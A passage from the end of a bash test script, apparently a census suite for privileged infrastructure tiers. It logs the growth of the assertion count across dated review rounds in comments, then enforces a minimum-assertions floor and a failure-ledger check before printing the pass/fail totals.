#   mutants. Measured: 965 ran.
# 965 -> 967 (2026-12-23, #12158 PR 2 review): 1 landing + 1 RED verdict for g7e-cross-project-reference-broad.
# 967 -> 973 (2026-12-24, #14426 G6c3 retired-key widening): +3 landings + 2 RED verdicts + 1 must-PASS verdict = +6.
# 973 -> 973 (2026-12-26, #12158 revoke PR): -2 (landing + verdict of g1-2j), +2 (landing + verdict of g4-15). Measured: 973 ran.
# 973 -> 1015 (2027-01-01, #14331 PR C): +3 live census rows (G9a, G9b, G9c) + 3 empty-scan dispatch controls + 18 landings + 18 verdicts = +42.
# 1015 -> 1084 (2027-01-01, #14331 PR C review round 1): +3 empty-scan g8_cause + +15 existing Guard 9 g8_cause + 17 new RED mutants x 3 (landing + verdict + g8_cause) = +69. Measured: 1084 ran.
# 1084 -> 1096 (2027-01-01, #14331 PR C review round 2): +4 new RED mutants x 3 (landing + verdict + g8_cause) = +12. Measured: 1096 ran.
# 1096 -> 1105 (2027-01-01, #14331 PR C review round 3): +3 new RED mutants x 3 (landing + verdict + g8_cause) = +9. Measured: 1105 ran.
# 1105 -> 1135 (2027-01-01, #14331 PR C escalated panel round 4): +10 net single-cause RED mutants x 3 (landing + verdict + g8_cause) = +30. Measured: 1135 ran.
FLOOR=1135
if [ "$_ran" -lt "$FLOOR" ]; then
  printf 'FAIL ANTI-VACUITY: only %s assertions ran, floor is %s — cases were deleted or the suite exited early.\n' "$_ran" "$FLOOR" >&2
  exit 1
fi
if [ "${#FAILURES[@]}" -ne "$fails" ]; then
  printf 'FAIL LEDGER: %s failures counted but %s recorded\n' "$fails" "${#FAILURES[@]}" >&2; exit 1
fi
printf '\n=== infra-privileged-tier-census: %d passed, %d failed ===\n\n' "$passes" "$fails"
_REACHED_VERDICT=1
exit $(( ${#FAILURES[@]} > 0 ))
